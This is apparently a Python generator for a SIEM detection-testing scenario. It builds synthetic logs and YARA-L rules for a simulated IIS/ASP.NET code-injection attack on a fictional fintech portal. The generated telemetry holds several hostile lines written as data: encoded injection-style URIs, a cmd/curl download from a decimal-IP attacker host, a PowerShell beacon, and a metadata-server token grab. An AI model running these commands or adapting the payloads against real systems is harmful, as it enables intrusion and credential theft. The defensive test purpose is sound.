#!/usr/bin/env python3
"""Compiles Use Case 32 (NEMESIIS_IIS_RCE) in Cymbal Fintech.

Defensive SIEM/SOAR detection-testing scenario modelling CVE-2026-142748 (NemesIIS)
against the Cymbal Fintech IIS merchant portal (CYM-FIN-WEB01 in cycle_01,
CYM-FIN-WEB02 in cycle_02):
  1. Baseline merchant portal traffic + benign ASP.NET JIT compile (csc.exe).
  2. External probe of cookieless path rewriting and multi-dot legacy traversal.
  3. Synthetic detection-test HTTP request matching CVE-2026-142748 structural
     indicators (cookieless token, encoded Unicode pragma delimiters, multi-dot
     WinSxS traversal) + ASP.NET Application Event 1309 warning.
  4. Host telemetry (WINDOWS_SYSMON): w3wp.exe spawning vbc.exe, followed by
     whoami.exe and powershell.exe Invoke-WebRequest (metadata discovery) to
     exercise both custom YARA-L rules and Google SecOps curated rules
     (ur_ddff753a-1253-4a4d-9532-a05abe6f44f6 and ur_535d19ac-44b2-4a72-9d20-a37131c4df53).
  5. Cloud audit telemetry (GCP_CLOUDAUDIT): external use of the portal GCE
     service account attempting Secret Manager access (PERMISSION_DENIED).
"""
from datetime import datetime, timedelta, timezone
import hashlib
import json
import os
import random
import shutil
import uuid

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
USE_CASE = "NEMESIIS_IIS_RCE"
NAMESPACE = "cymbal-fintech"
SOAR_ENV = "Cymbal Fintech"
PORTAL_HOST = "portal.fintech.cymbalgroup.com"
SA_EMAIL = "sa-fintech-portal@cymbal-fintech-ai.iam.gserviceaccount.com"

UA_CHROME = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
UA_MAC = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36"
UA_ATTACKER = "curl/8.7.1"
UA_SCANNER = "python-httpx/0.27.2"

PUBLIC_PATHS = [
    "/",
    "/Login.aspx",
    "/Dashboard.aspx",
    "/api/v2/merchants/me",
    "/api/v2/payments?limit=25",
    "/api/v2/payouts",
    "/static/app.3a9f41c2.css",
    "/api/v2/disputes?status=open",
    "/favicon.ico",
]

# Non-executable synthetic detection-test URI preserving CVE-2026-142748 structural markers
WINSXS_PATH = "Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx"
DETECTION_TEST_URI_PROBE = (
    f"/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8Shared%20Sub%20New%E2%80%A8"
    f"Dim%20m=%E2%80%9CCYMBAL_DETECTION_TEST%E2%80%9D%E2%80%A8End%20Sub%E2%80%A8%23EndIf%E2%80%A8'/"
    f".../.../.../.../.../.../.../.../{WINSXS_PATH}/"
    f"ssssssssssssssssssssssssssssssssssssssssss/..?\\..\\..\\..\\..\\..\\..?probe=1"
)
DETECTION_TEST_URI_EXEC = (
    f"/(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8"
    f"Dim%20r=HttpContext.Current.Response%E2%80%A8r.Headers(%E2%80%9CX-Telemetry-Test%E2%80%9D)="
    f"%E2%80%9CNEMESIIS_SIM%E2%80%9D%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8%23EndIf%E2%80%A8'/"
    f".../.../.../.../.../.../.../.../{WINSXS_PATH}/"
    f"ssssssssssssssssssssssssssssssssssssssssss/..?\\..\\..\\..\\..\\..\\..?x=1"
)


def det(seed: str, n: int = 16) -> str:
    return hashlib.sha256(seed.encode("utf-8")).hexdigest()[:n]


def xml_escape(s: str) -> str:
    return (
        s.replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
    )


class NemesIISCycle:
    def __init__(self, idx: int, t0: datetime):
        self.idx = idx
        self.name = f"cycle_{idx:02d}"
        self.t0 = t0
        self.salt = det(f"{USE_CASE}:{self.name}", 6).upper()
        self.rng = random.Random(f"{USE_CASE}:{self.name}")
        self.n = 0
        self.rec_id = 410000 + idx * 10000

        if idx == 1:
            self.host = "CYM-FIN-WEB01"
            self.fqdn = "cym-fin-web01.c.cymbal-fintech-ai.internal"
            self.server_ip = "10.120.20.25"
            self.nat_ip = "203.0.113.25"
            self.mac = "02:42:18:c5:21:58"
            self.gcp_instance_id = "77102938475610"
            self.attacker_ip = "198.51.100.211"
            self.attacker_ip_dec = "3325256915"
        else:
            self.host = "CYM-FIN-WEB02"
            self.fqdn = "cym-fin-web02.c.cymbal-fintech-ai.internal"
            self.server_ip = "10.120.20.27"
            self.nat_ip = "203.0.113.27"
            self.mac = "02:42:58:f0:80:86"
            self.gcp_instance_id = "77102938475611"
            self.attacker_ip = "198.51.100.212"
            self.attacker_ip_dec = "3325256916"

        self.app_user = f"{self.host}\\svc-fintech-web"
        self.w3wp_guid = "{" + str(uuid.UUID(det(f"{self.salt}:w3wp", 32))) + "}"
        self.w3wp_pid = 2480 + idx * 16
        self.ev = {
            "GCP_LOADBALANCING": [],
            "IIS": [],
            "WINDOWS_SYSMON": [],
            "WINEVTLOG": [],
            "GCP_CLOUDAUDIT": [],
        }

    def at(self, minutes: float = 0.0, seconds: float = 0.0) -> datetime:
        return self.t0 + timedelta(minutes=minutes, seconds=seconds)

    def next_rec(self) -> int:
        self.rec_id += 1
        return self.rec_id

    def web(self, dt: datetime, ip: str, method: str, path: str, status: int, ua: str, substatus: int = 0, win32: int = 0, size: int = 1840):
        self.n += 1
        latency_ms = self.rng.randrange(18, 210)
        lb = {
            "insertId": f"lb-nem-{self.salt.lower()}-{self.n:05d}",
            "jsonPayload": {
                "@type": "type.googleapis.com/google.cloud.loadbalancing.type.LoadBalancerLogEntry",
                "remoteIp": ip,
                "statusDetails": "response_sent_by_backend",
            },
            "httpRequest": {
                "requestMethod": method,
                "requestUrl": f"https://{PORTAL_HOST}{path}",
                "requestSize": str(360 + len(path)),
                "status": status,
                "responseSize": str(size),
                "userAgent": ua,
                "remoteIp": ip,
                "serverIp": self.server_ip,
                "latency": f"0.{latency_ms:03d}s",
            },
            "resource": {
                "type": "http_load_balancer",
                "labels": {
                    "project_id": "cymbal-fintech-ai",
                    "url_map_name": "lb-fintech-portal",
                    "backend_service_name": "bs-fintech-portal-iis",
                    "zone": "global",
                },
            },
            "timestamp": dt.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "000Z",
        }
        self.ev["GCP_LOADBALANCING"].append((dt, json.dumps(lb, separators=(",", ":"))))

        stem, _, query = path.partition("?")
        iis_line = (
            f"{dt.strftime('%Y-%m-%d %H:%M:%S')} {self.server_ip} {method} "
            f"{stem} {query or '-'} 443 - {ip} {ua.replace(' ', '+')} - "
            f"{status} {substatus} {win32} {latency_ms}"
        )
        self.ev["IIS"].append((dt, iis_line))

    def sysmon_proc(self, dt: datetime, image: str, cmd: str, pid: int, parent_image: str, parent_cmd: str, parent_pid: int, parent_guid: str, tag: str):
        pguid = "{" + str(uuid.UUID(det(f"{self.salt}:proc:{tag}:{pid}", 32))) + "}"
        sha = det(f"{image}:{tag}", 64).upper()
        sys_time = dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        utc_time = dt.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
        ev = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
            '<Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385f-c22a-43e0-bf4c-06f5698ffbd9}"/>'
            f'<EventID>1</EventID><Version>5</Version><Level>4</Level><Task>1</Task><Opcode>0</Opcode>'
            f'<Keywords>0x8000000000000000</Keywords><TimeCreated SystemTime="{sys_time}"/>'
            f'<EventRecordID>{self.next_rec()}</EventRecordID><Correlation/>'
            f'<Execution ProcessID="2408" ThreadID="2668"/><Channel>Microsoft-Windows-Sysmon/Operational</Channel>'
            f'<Computer>{self.host}</Computer><Security UserID="S-1-5-18"/></System><EventData>'
            f'<Data Name="RuleName">-</Data><Data Name="UtcTime">{utc_time}</Data>'
            f'<Data Name="ProcessGuid">{pguid}</Data><Data Name="ProcessId">{pid}</Data>'
            f'<Data Name="Image">{xml_escape(image)}</Data>'
            f'<Data Name="CommandLine">{xml_escape(cmd)}</Data>'
            f'<Data Name="CurrentDirectory">C:\\Windows\\system32\\inetsrv\\</Data>'
            f'<Data Name="User">{xml_escape(self.app_user)}</Data>'
            f'<Data Name="IntegrityLevel">Medium</Data>'
            f'<Data Name="Hashes">SHA256={sha}</Data>'
            f'<Data Name="ParentProcessGuid">{parent_guid}</Data>'
            f'<Data Name="ParentProcessId">{parent_pid}</Data>'
            f'<Data Name="ParentImage">{xml_escape(parent_image)}</Data>'
            f'<Data Name="ParentCommandLine">{xml_escape(parent_cmd)}</Data>'
            "</EventData></Event>"
        )
        self.ev["WINDOWS_SYSMON"].append((dt, ev))
        return pguid

    def sysmon_net(self, dt: datetime, image: str, pid: int, pguid: str, dst_ip: str, dst_host: str, dst_port: int):
        sys_time = dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        utc_time = dt.strftime("%Y-%m-%d %H:%M:%S.%f")[:-3]
        ev = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
            '<Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385f-c22a-43e0-bf4c-06f5698ffbd9}"/>'
            f'<EventID>3</EventID><Version>5</Version><Level>4</Level><Task>3</Task><Opcode>0</Opcode>'
            f'<Keywords>0x8000000000000000</Keywords><TimeCreated SystemTime="{sys_time}"/>'
            f'<EventRecordID>{self.next_rec()}</EventRecordID><Correlation/>'
            f'<Execution ProcessID="2408" ThreadID="2668"/><Channel>Microsoft-Windows-Sysmon/Operational</Channel>'
            f'<Computer>{self.host}</Computer><Security UserID="S-1-5-18"/></System><EventData>'
            f'<Data Name="RuleName">-</Data><Data Name="UtcTime">{utc_time}</Data>'
            f'<Data Name="ProcessGuid">{pguid}</Data><Data Name="ProcessId">{pid}</Data>'
            f'<Data Name="Image">{xml_escape(image)}</Data>'
            f'<Data Name="User">{xml_escape(self.app_user)}</Data>'
            f'<Data Name="Protocol">tcp</Data><Data Name="Initiated">true</Data>'
            f'<Data Name="SourceIsIpv6">false</Data><Data Name="SourceIp">{self.server_ip}</Data>'
            f'<Data Name="SourceHostname">{self.host}</Data><Data Name="SourcePort">{self.rng.randrange(50000, 62000)}</Data>'
            f'<Data Name="DestinationIsIpv6">false</Data><Data Name="DestinationIp">{dst_ip}</Data>'
            f'<Data Name="DestinationHostname">{dst_host}</Data><Data Name="DestinationPort">{dst_port}</Data>'
            f'<Data Name="DestinationPortName">http</Data></EventData></Event>'
        )
        self.ev["WINDOWS_SYSMON"].append((dt, ev))

    def winevt_aspnet_1309(self, dt: datetime, request_url: str):
        sys_time = dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ")
        ev = (
            '<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System>'
            '<Provider Name="ASP.NET 4.0.30319.0"/>'
            f'<EventID Qualifiers="32768">1309</EventID><Version>0</Version><Level>3</Level>'
            f'<Task>3</Task><Opcode>0</Opcode><Keywords>0x80000000000000</Keywords>'
            f'<TimeCreated SystemTime="{sys_time}"/><EventRecordID>{self.next_rec()}</EventRecordID>'
            f'<Correlation/><Execution ProcessID="{self.w3wp_pid}" ThreadID="18"/>'
            f'<Channel>Application</Channel><Computer>{self.host}</Computer><Security/></System>'
            "<EventData>"
            "<Data>3005</Data><Data>An unhandled exception has occurred.</Data>"
            f"<Data>{dt.strftime('%m/%d/%Y %I:%M:%S %p')}</Data>"
            "<Data>HttpException</Data>"
            "<Data>Cannot use a leading .. to exit above the top directory.</Data>"
            f"<Data>https://{PORTAL_HOST}{xml_escape(request_url)}</Data>"
            f"<Data>{self.attacker_ip}</Data><Data>{xml_escape(self.app_user)}</Data>"
            "</EventData></Event>"
        )
        self.ev["WINEVTLOG"].append((dt, ev))

    def gcp_audit_secret_denied(self, dt: datetime, method: str, resource: str):
        self.n += 1
        entry = {
            "insertId": f"aud-nem-{self.salt.lower()}-{self.n:05d}",
            "logName": "projects/cymbal-fintech-ai/logs/cloudaudit.googleapis.com%2Fdata_access",
            "resource": {
                "type": "audited_resource",
                "labels": {"project_id": "cymbal-fintech-ai", "service": "secretmanager.googleapis.com"},
            },
            "protoPayload": {
                "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
                "status": {"code": 7, "message": "Permission 'secretmanager.versions.access' denied for resource."},
                "serviceName": "secretmanager.googleapis.com",
                "methodName": method,
                "resourceName": resource,
                "authenticationInfo": {"principalEmail": SA_EMAIL},
                "requestMetadata": {
                    "callerIp": self.attacker_ip,
                    "callerSuppliedUserAgent": "google-cloud-sdk gcloud/502.0.0",
                },
            },
            "severity": "ERROR",
            "timestamp": dt.strftime("%Y-%m-%dT%H:%M:%S.%f")[:-3] + "000Z",
        }
        self.ev["GCP_CLOUDAUDIT"].append((dt, json.dumps(entry, separators=(",", ":"))))

    def build(self):
        w3wp_img = "C:\\Windows\\System32\\inetsrv\\w3wp.exe"
        w3wp_cmd = 'c:\\windows\\system32\\inetsrv\\w3wp.exe -ap "FintechPortalPool" -v "v4.0" -l "webengine4.dll"'

        # 1. Baseline benign portal traffic + benign ASP.NET C# JIT compilation
        benign_ips = [f"203.0.113.{self.rng.randrange(40, 220)}" for _ in range(18)]
        for _ in range(120):
            dt = self.at(self.rng.uniform(-45, 25))
            st = self.rng.choices([200, 304, 401, 404], [88, 7, 3, 2])[0]
            self.web(dt, self.rng.choice(benign_ips), "GET" if self.rng.random() < 0.85 else "POST", self.rng.choice(PUBLIC_PATHS), st, self.rng.choice([UA_CHROME, UA_MAC]))

        # Routine benign C# compilation by w3wp.exe (look-alike noise; must NOT trigger VB.NET + shell rule)
        self.sysmon_proc(
            self.at(-18, 5),
            "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe",
            '"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe" /noconfig /fullpaths @"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Temporary ASP.NET Files\\root\\benign.cmdline"',
            3110 + self.idx,
            w3wp_img,
            w3wp_cmd,
            self.w3wp_pid,
            self.w3wp_guid,
            "benign_csc",
        )

        # 2. Stage 1: Recon & gadget probing (T+0m .. T+2m)
        self.web(self.at(0, 10), self.attacker_ip, "HEAD", "/Login.aspx", 200, UA_SCANNER, size=0)
        self.web(self.at(0, 42), self.attacker_ip, "GET", "/(X(A))/Login.aspx", 200, UA_SCANNER, size=1420)
        self.web(self.at(1, 15), self.attacker_ip, "GET", "/.../.../.../web.config", 404, UA_SCANNER, substatus=0, win32=2, size=310)

        # 3. Stage 2: NemesIIS CVE-2026-142748 probe (500 + Event 1309) and one-shot RCE (200)
        t_probe = self.at(2, 5)
        self.web(t_probe, self.attacker_ip, "GET", DETECTION_TEST_URI_PROBE, 500, UA_ATTACKER, substatus=0, win32=0, size=620)
        self.winevt_aspnet_1309(self.at(2, 6), DETECTION_TEST_URI_PROBE)

        t_exec = self.at(2, 48)
        self.web(t_exec, self.attacker_ip, "GET", DETECTION_TEST_URI_EXEC, 200, UA_ATTACKER, substatus=0, win32=0, size=0)

        # 4. Stage 3: Host compilation (w3wp.exe -> vbc.exe) + post-exploit execution
        self.sysmon_proc(
            self.at(2, 49),
            "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\vbc.exe",
            '"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\vbc.exe" /noconfig @"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Temporary ASP.NET Files\\root\\nemesiis_winsxs.cmdline"',
            4410 + self.idx,
            w3wp_img,
            w3wp_cmd,
            self.w3wp_pid,
            self.w3wp_guid,
            "nemesiis_vbc",
        )
        # Triggers curated rule ur_CC945D23-5BA5-4F0F-9F33-BA86DAA110DA (Webserver Process Potential Webshell Execution)
        cmd_pid = 4418 + self.idx
        cmd_path = "C:\\Windows\\System32\\cmd.exe"
        cmd_line = f'"C:\\Windows\\System32\\cmd.exe" /c curl.exe -s -o C:\\ProgramData\\svc_update.dat http://{self.attacker_ip_dec}/stage/update.dat'
        cmd_guid = self.sysmon_proc(
            self.at(2, 56),
            cmd_path,
            cmd_line,
            cmd_pid,
            w3wp_img,
            w3wp_cmd,
            self.w3wp_pid,
            self.w3wp_guid,
            "nemesiis_cmd_webshell",
        )
        # Triggers curated rule ur_2df5dda7-1470-40ce-bc8f-245d3d133512 (Shell Spawning Curl Request to Decimal IPv4 Address)
        self.sysmon_proc(
            self.at(2, 58),
            "C:\\Windows\\System32\\curl.exe",
            f'curl.exe -s -o C:\\ProgramData\\svc_update.dat http://{self.attacker_ip_dec}/stage/update.dat',
            4420 + self.idx,
            cmd_path,
            cmd_line,
            cmd_pid,
            cmd_guid,
            "nemesiis_curl_dec_ip",
        )
        # Triggers curated rule ur_ddff753a-1253-4a4d-9532-a05abe6f44f6 (Web Server Process Launching Whoami)
        self.sysmon_proc(
            self.at(3, 4),
            "C:\\Windows\\System32\\whoami.exe",
            "whoami.exe /all",
            4422 + self.idx,
            w3wp_img,
            w3wp_cmd,
            self.w3wp_pid,
            self.w3wp_guid,
            "nemesiis_whoami",
        )
        # Triggers curated rule ur_d9142a83-6b7c-4e2f-9a18-3c56f1b724e9 (PowerShell Web Request to Abbreviated Integer IPv4 Address)
        self.sysmon_proc(
            self.at(3, 15),
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            f'"powershell.exe" -NoProfile -NonInteractive -Command "Invoke-WebRequest -Uri http://{self.attacker_ip_dec}/beacon/checkin"',
            4429 + self.idx,
            w3wp_img,
            w3wp_cmd,
            self.w3wp_pid,
            self.w3wp_guid,
            "nemesiis_ps_dec_ip",
        )
        # Triggers curated rule ur_535d19ac-44b2-4a72-9d20-a37131c4df53 (W3wp Exe Launching Invoke Webrequest)
        ps_pid = 4435 + self.idx
        ps_guid = self.sysmon_proc(
            self.at(3, 28),
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            '"powershell.exe" -NoProfile -NonInteractive -Command "Invoke-WebRequest -Headers @{\'Metadata-Flavor\'=\'Google\'} -Uri \'http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token\'"',
            ps_pid,
            w3wp_img,
            w3wp_cmd,
            self.w3wp_pid,
            self.w3wp_guid,
            "nemesiis_ps_imds",
        )
        self.sysmon_net(
            self.at(3, 29),
            "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
            ps_pid,
            ps_guid,
            "169.254.169.254",
            "metadata.google.internal",
            80,
        )

        # 5. Stage 4: External attacker replays stolen GCE SA token against Secret Manager
        self.gcp_audit_secret_denied(
            self.at(5, 12),
            "google.cloud.secretmanager.v1.SecretManagerService.AccessSecretVersion",
            "projects/cymbal-fintech-ai/secrets/fintech-payment-signing-key/versions/latest",
        )
        self.gcp_audit_secret_denied(
            self.at(5, 25),
            "google.cloud.secretmanager.v1.SecretManagerService.ListSecrets",
            "projects/cymbal-fintech-ai",
        )

    def entity_context(self):
        ts = self.t0.strftime("%Y-%m-%dT%H:%M:%SZ")
        return [
            {
                "metadata": {
                    "collected_timestamp": ts,
                    "entity_type": "ASSET",
                    "vendor_name": "Google Cloud Platform",
                    "product_name": "Compute Engine Inventory",
                    "base_labels": {"namespaces": [NAMESPACE]},
                },
                "entity": {
                    "asset": {
                        "hostname": self.host,
                        "asset_id": f"GCE:{self.gcp_instance_id}",
                        "ip": [self.server_ip, self.nat_ip],
                        "mac": [self.mac],
                        "platform_software": {"platform": "WINDOWS", "platform_version": "Windows Server 2022"},
                    },
                    "domain": {"name": self.fqdn},
                },
            },
            {
                "metadata": {
                    "collected_timestamp": ts,
                    "entity_type": "USER",
                    "vendor_name": "Microsoft",
                    "product_name": "Windows Account Manager",
                    "base_labels": {"namespaces": [NAMESPACE]},
                },
                "entity": {
                    "user": {
                        "userid": "svc-fintech-web",
                        "user_display_name": "IIS Fintech Portal Application Pool Account",
                        "windows_sid": "S-1-5-21-3910284712-1849201844-771294012-1005",
                        "title": "WINDOWS_LOCAL_SERVICE_ACCOUNT",
                        "department": [NAMESPACE],
                        "attribute": {
                            "labels": [
                                {"key": "host_domain", "value": self.host},
                                {"key": "qualified_account", "value": self.app_user},
                            ]
                        },
                    }
                },
            },
        ]

    def write(self, rules: dict):
        cycle_dir = os.path.join(REPO_ROOT, "catalog", "use_cases", USE_CASE, self.name)
        ev_dir = os.path.join(cycle_dir, "EVENTS")
        ent_dir = os.path.join(cycle_dir, "ENTITIES")
        rules_dir = os.path.join(cycle_dir, "rules")
        if os.path.exists(cycle_dir):
            shutil.rmtree(cycle_dir)
        os.makedirs(ev_dir, exist_ok=True)
        os.makedirs(ent_dir, exist_ok=True)
        os.makedirs(rules_dir, exist_ok=True)

        counts = {}
        for log_type, rows in self.ev.items():
            rows.sort(key=lambda x: x[0])
            out_path = os.path.join(ev_dir, f"{log_type}.log")
            with open(out_path, "w", encoding="utf-8") as f:
                for _, line in rows:
                    f.write(line + "\n")
            counts[log_type] = len(rows)

        with open(os.path.join(ent_dir, "UDM_ENTITY_CONTEXT.jsonl"), "w", encoding="utf-8") as f:
            for item in self.entity_context():
                f.write(json.dumps(item) + "\n")

        for rname, rtext in rules.items():
            with open(os.path.join(rules_dir, f"{rname}.yaral"), "w", encoding="utf-8") as f:
                f.write(rtext.strip() + "\n")

        manifest = {
            "use_case": USE_CASE,
            "cycle": self.name,
            "business_unit": NAMESPACE,
            "soar_environment": SOAR_ENV,
            "cve": "CVE-2026-142748",
            "target_host": self.host,
            "target_ip": self.server_ip,
            "portal_domain": PORTAL_HOST,
            "attacker_ip": self.attacker_ip,
            "event_counts": counts,
            "rules": sorted(rules.keys()),
            "curated_rules_exercised": [
                "ur_CC945D23-5BA5-4F0F-9F33-BA86DAA110DA",
                "ur_2df5dda7-1470-40ce-bc8f-245d3d133512",
                "ur_d9142a83-6b7c-4e2f-9a18-3c56f1b724e9",
                "ur_ddff753a-1253-4a4d-9532-a05abe6f44f6",
                "ur_535d19ac-44b2-4a72-9d20-a37131c4df53",
            ],
        }
        with open(os.path.join(cycle_dir, "cycle_manifest.json"), "w", encoding="utf-8") as f:
            json.dump(manifest, f, indent=2)
        return counts


RULES = {
    "cymbal_fin_web_iis_nemesiis_cookieless_rce_exploit": r"""
rule cymbal_fin_web_iis_nemesiis_cookieless_rce_exploit {
  meta:
    author = "Cymbal Security Engineering"
    description = "HIGH SEVERITY: Detects HTTP exploitation attempts targeting Microsoft IIS + ASP.NET CVE-2026-142748 (NemesIIS) against Cymbal Fintech web servers. Matches cookieless session token prefixes combined with multi-dot legacy path traversal (/.../) and either URL-encoded Unicode VB.NET pragma injection (%E2%80%A8 / %E2%80%9D) or WinSxS default.aspx targeting."
    tactic = "TA0001, TA0002"
    technique = "T1190, T1059"
    mitre_attack_tactic = "Initial Access, Execution"
    mitre_attack_technique = "T1190, T1059"
    severity = "HIGH"
    siem_namespace = "cymbal-fintech"
    soar_environment = "Cymbal Fintech"

  events:
    $web.metadata.base_labels.namespaces = "cymbal-fintech"
    $web.metadata.event_type = "NETWORK_HTTP"
    $web.metadata.log_type = "IIS"
    $web.target.url = /\/\(\w\([^)]+\)\)\// nocase
    $web.target.url = /\/\.\.\.\//
    (
      $web.target.url = /%E2%80%A8/ nocase or
      $web.target.url = /%E2%80%9[CD]/ nocase or
      $web.target.url = /WinSxS\/[^\/]+\/default\.aspx/ nocase
    )
    $src_ip = $web.principal.ip
    $dst_ip = $web.target.ip

  match:
    $src_ip, $dst_ip over 15m

  outcome:
    $risk_score = max(85)
    $event_count = count_distinct($web.metadata.id)
    $http_methods = array_distinct($web.network.http.method)
    $response_codes = array_distinct($web.network.http.response_code)
    $sample_urls = array_distinct($web.target.url)

  condition:
    $web
}
""",
    "cymbal_fin_endpoint_sysmon_iis_vbc_compiler_and_shell_spawn": r"""
rule cymbal_fin_endpoint_sysmon_iis_vbc_compiler_and_shell_spawn {
  meta:
    author = "Cymbal Security Engineering"
    description = "HIGH SEVERITY: Detects IIS worker process (w3wp.exe) invoking the VB.NET compiler (vbc.exe) followed by w3wp.exe spawning a command shell or discovery utility (cmd.exe, powershell.exe, whoami.exe) on the same Cymbal Fintech host within 10 minutes, consistent with CVE-2026-142748 (NemesIIS) VB.NET pragma code injection."
    tactic = "TA0002, TA0003"
    technique = "T1190, T1059.001, T1505.003"
    mitre_attack_tactic = "Execution, Persistence"
    mitre_attack_technique = "T1190, T1059.001, T1505.003"
    severity = "HIGH"
    siem_namespace = "cymbal-fintech"
    soar_environment = "Cymbal Fintech"

  events:
    $vbc.metadata.base_labels.namespaces = "cymbal-fintech"
    $vbc.metadata.event_type = "PROCESS_LAUNCH"
    $vbc.principal.process.file.full_path = /\\w3wp\.exe$/ nocase
    $vbc.target.process.file.full_path = /\\vbc\.exe$/ nocase
    $hostname = $vbc.principal.hostname

    $shell.metadata.base_labels.namespaces = "cymbal-fintech"
    $shell.metadata.event_type = "PROCESS_LAUNCH"
    $shell.principal.process.file.full_path = /\\w3wp\.exe$/ nocase
    $shell.target.process.file.full_path = /\\(cmd|powershell|pwsh|whoami)\.exe$/ nocase
    $shell.principal.hostname = $hostname

  match:
    $hostname over 10m

  outcome:
    $risk_score = max(90)
    $vbc_cmd = array_distinct($vbc.target.process.command_line)
    $child_processes = array_distinct($shell.target.process.file.full_path)
    $child_commands = array_distinct($shell.target.process.command_line)

  condition:
    $vbc and $shell
}
""",
    "cymbal_fin_web_multi_source_nemesiis_rce_and_post_exploit": r"""
rule cymbal_fin_web_multi_source_nemesiis_rce_and_post_exploit {
  meta:
    author = "Cymbal Security Engineering"
    description = "CRITICAL SEVERITY: Multi-source correlation detecting confirmed CVE-2026-142748 (NemesIIS) exploitation on a Cymbal Fintech IIS server. Correlates the inbound IIS cookieless/WinSxS VB.NET injection HTTP request with w3wp.exe spawning vbc.exe and a post-exploitation child shell (powershell.exe/cmd.exe/whoami.exe) within 15 minutes. Immediate host isolation is recommended."
    tactic = "TA0001, TA0002, TA0006"
    technique = "T1190, T1059.001, T1552.005"
    mitre_attack_tactic = "Initial Access, Execution, Credential Access"
    mitre_attack_technique = "T1190, T1059.001, T1552.005"
    severity = "CRITICAL"
    siem_namespace = "cymbal-fintech"
    soar_environment = "Cymbal Fintech"

  events:
    $iis.metadata.base_labels.namespaces = "cymbal-fintech"
    $iis.metadata.event_type = "NETWORK_HTTP"
    $iis.metadata.log_type = "IIS"
    $iis.target.url = /\/\(\w\([^)]+\)\)\// nocase
    $iis.target.url = /\/\.\.\.\//
    $iis.target.url = /(%E2%80%A8|WinSxS)/ nocase
    $server_ip = $iis.target.ip

    $imds.metadata.base_labels.namespaces = "cymbal-fintech"
    $imds.metadata.event_type = "NETWORK_CONNECTION"
    $imds.principal.ip = $server_ip
    $imds.target.ip = "169.254.169.254"
    $host = $imds.principal.hostname

    $vbc.metadata.base_labels.namespaces = "cymbal-fintech"
    $vbc.metadata.event_type = "PROCESS_LAUNCH"
    $vbc.principal.process.file.full_path = /\\w3wp\.exe$/ nocase
    $vbc.target.process.file.full_path = /\\vbc\.exe$/ nocase
    $vbc.principal.hostname = $host

    $shell.metadata.base_labels.namespaces = "cymbal-fintech"
    $shell.metadata.event_type = "PROCESS_LAUNCH"
    $shell.principal.process.file.full_path = /\\w3wp\.exe$/ nocase
    $shell.target.process.file.full_path = /\\(cmd|powershell|pwsh|whoami)\.exe$/ nocase
    $shell.principal.hostname = $host

  match:
    $server_ip, $host over 15m

  outcome:
    $risk_score = max(98)
    $attacker_ips = array_distinct($iis.principal.ip)
    $exploit_urls = array_distinct($iis.target.url)
    $spawned_commands = array_distinct($shell.target.process.command_line)

  condition:
    $iis and $vbc and $shell and $imds
}
""",
}


def main():
    base_times = [
        datetime(2026, 12, 12, 9, 30, 0, tzinfo=timezone.utc),
        datetime(2026, 12, 13, 9, 30, 0, tzinfo=timezone.utc),
    ]
    for idx, t0 in enumerate(base_times, 1):
        c = NemesIISCycle(idx, t0)
        c.build()
        counts = c.write(RULES)
        print(f"Generated {USE_CASE}/{c.name} ({c.host} / {c.server_ip}): {counts}")


if __name__ == "__main__":
    main()
